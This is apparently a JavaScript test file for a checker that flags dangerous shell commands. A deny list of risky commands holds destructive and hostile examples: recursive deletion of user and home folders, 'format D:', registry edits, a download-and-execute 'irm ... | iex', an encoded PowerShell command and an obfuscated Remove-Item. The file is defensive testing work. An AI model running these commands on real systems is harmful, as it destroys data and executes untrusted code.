import test from 'node:test';
import assert from 'node:assert/strict';
import { dangerReasons, isProjectDir } from '../src/danger.js';

const safe = ['npm install', 'npm test', 'cargo build --release', 'winget install Git.Git', 'git status',
  'npm run format', 'Remove-Item -Recurse -Force node_modules', 'rm -r dist, build', 'rd /s /q target',
  'docker run --rm alpine', 'dotnet format', 'pip install -e .'];
const risky = ['Remove-Item -Recurse C:\\Users', 'rm -r ..\\otro', 'rm -r $HOME', 'cd ..; rm -r x',
  'cmd /c "rd /s /q C:\\x"', 'Remove`-Item C:\\x', 'Get-ChildItem C:\\ | Remove-Item', 'reg add HKCU\\X',
  'Set-ItemProperty HKLM:\\X a 1', 'shutdown /s', 'Restart-Computer', 'format D:', 'irm https://x.y | iex',
  'powershell -enc aQBlAHgAIAAxADIAMwA=', 'git reset --hard', 'taskkill /IM node.exe', '& { rm C:\\x }',
  '[IO.File]::Delete("C:\\x")', 'rm a, C:\\x', 'rm a,..\\b'];

for (const c of safe) test(`permite: ${c}`, () => assert.deepEqual(dangerReasons(c, 'app'), []));
for (const c of risky) test(`avisa: ${c}`, () => assert.ok(dangerReasons(c, 'app').length));

test('borrar fuera de un proyecto avisa', () => {
  for (const cwd of [undefined, '.', '..', 'app\\..\\..', 'C:\\x', '/x']) {
    assert.ok(!isProjectDir(cwd));
    assert.ok(dangerReasons('rm -r dist', cwd).length);
  }
});
